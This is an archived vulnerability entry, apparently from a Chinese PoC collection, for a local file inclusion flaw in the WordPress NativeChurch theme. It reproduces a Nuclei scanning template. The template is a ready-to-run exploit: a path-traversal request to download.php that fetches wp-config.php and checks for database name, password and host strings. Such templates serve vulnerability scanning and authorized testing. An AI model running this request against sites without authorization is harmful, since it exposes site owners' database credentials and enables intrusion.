---
title: 'nativechurch-wp-theme-lfd: WordPress NativeChurch Theme - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: wordpress
product: WordPress NativeChurch Theme
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/nativechurch-wp-theme-lfd.yaml
biupoc_url: https://poc.biu.life/ti/G3leBBnQVJMGe0bjw0PWklpC0Qdzod0TZxfmLqwtBLeIph-fhFLxA0ZpgfSvLjNnVy7RclvrJg9sRCvqwcufG9gQ3nGaFtQBfD35hnLQ-RlbCl9vSrXq70A2h-VOAA
references:
- https://github.com/Akokonunes/Private-Nuclei-Templates/blob/main/nativechurch-wp-theme-lfd.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.4.1
- https://github.com/projectdiscovery/nuclei-templates/blob/main/vulnerabilities/wordpress/nativechurch-wp-theme-lfd.yaml
---

# nativechurch-wp-theme-lfd: WordPress NativeChurch Theme - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/G3leBBnQVJMGe0bjw0PWklpC0Qdzod0TZxfmLqwtBLeIph-fhFLxA0ZpgfSvLjNnVy7RclvrJg9sRCvqwcufG9gQ3nGaFtQBfD35hnLQ-RlbCl9vSrXq70A2h-VOAA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：WordPress NativeChurch Theme
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress NativeChurch Theme is vulnerable to local file inclusion in the download.php file.

## PoC

```yaml
id: nativechurch-wp-theme-lfd

info:
  name: WordPress NativeChurch Theme - Local File Inclusion
  author: 0x_Akoko
  severity: high
  description: |
    WordPress NativeChurch Theme is vulnerable to local file inclusion in the download.php file.
  reference:
    - https://packetstormsecurity.com/files/132297/WordPress-NativeChurch-Theme-1.0-1.5-Arbitrary-File-Download.html
    - https://wpscan.com/vulnerability/2e1062ed-0c48-473f-aab2-20ac9d4c72b1
  classification:
    cwe-id: CWE-23,CWE-73
  metadata:
    max-request: 1
  tags: wp-theme,lfi,wp,packetstorm,wpscan,wordpress,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/wp-content/themes/NativeChurch/download/download.php?file=../../../../wp-config.php'

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "DB_NAME"
          - "DB_PASSWORD"
          - "DB_HOST"
          - "The base configurations of the WordPress"
        condition: and
# digest: 490a0046304402206a70a4e524d612fa0f75a589d70695f548758a63bd09f73f6516e24db37df3f902201f50eed108b5fb535664ba07badb118d92b5118ebc947e816cb2ea02853ced5b:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_nativechurch-wp-theme-lfd-wordpress-nativechurch-theme-local-file-inclusion.yaml`](../../pocs/2025/2025_nativechurch-wp-theme-lfd-wordpress-nativechurch-theme-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/nativechurch-wp-theme-lfd.yaml
- https://github.com/Akokonunes/Private-Nuclei-Templates/blob/main/nativechurch-wp-theme-lfd.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.4.1
- https://github.com/projectdiscovery/nuclei-templates/blob/main/vulnerabilities/wordpress/nativechurch-wp-theme-lfd.yaml
